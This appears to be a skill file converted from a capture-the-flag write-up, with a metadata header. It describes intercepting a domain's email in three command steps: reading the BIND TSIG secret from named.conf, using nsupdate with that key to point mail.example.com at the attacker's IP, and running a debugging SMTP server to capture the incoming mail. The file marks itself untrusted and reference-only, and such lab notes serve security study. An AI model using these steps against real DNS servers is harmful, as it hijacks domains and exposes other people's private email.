---
id: challenge-receive-email-as-another-address-561e5b
name: receive email as another address
description: If target host has the domain for email e.g. “mail.example.com” and we can get BIND secret key, we can update
category: pwn
triggers: [receive email as another address, general, unknown, receive, email, another, address]
tools: [python, file]
artifacts: [.conf]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-24d2c79958e8
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# receive email as another address

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-24d2c79958e8.json` (`TECH-11C2421B4B8ED77A`)
**Source validation:** `imported`

## When to use

- receive email as another address
- general
- Unknown

## Steps

### 1. 1. Get BIND Secret Key

We need to get the BIND key in the config file.

```bash
# /etc/bind/named.conf

key "rndc-key" {
    algorithm hmac-sha256;
    secret "zBatC828gunRa...bA=";
};
```

### 2. 2. Update DNS Zone

After retrieving the BIND secret, update DNS zone to add the new record for receiving email, with subdomain and our ip address.

```bash
# -d: Debug mode
# -y: Set the literal TSIG (Transaction Signature) authentication key.
nsupdate -d -y hmac-sha256:rndc-key:zBatC828gunRa...bA=
Creating key...
namefromtext
keycreate
# Enter target domain
server example.com
# Enter the new record
# 86400: The TTL (Time-To-Live) for the DNS record. Set 86400 seconds (24 hours) here.
# IN: Internet
# A: A record
# {target_ip}: Set your local ip address
update add mail.example.com 86400 IN A {target_ip}
send
Reply from SOA query:

...
```

### 3. 3. Start SMTP Server

In local machine, start SMTP server for debugging when receiving email with “mail.example.com” from others. When receiving email, we should see the output in the terminal.

```bash
# -n: No setuid
# -c: Classname
sudo python3 -m smtpd -n -c DebuggingServer {target_ip}:25
```

**Expected:** output in the terminal.

## Placeholders to review

`TSIG`, `TTL`, `SOA`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
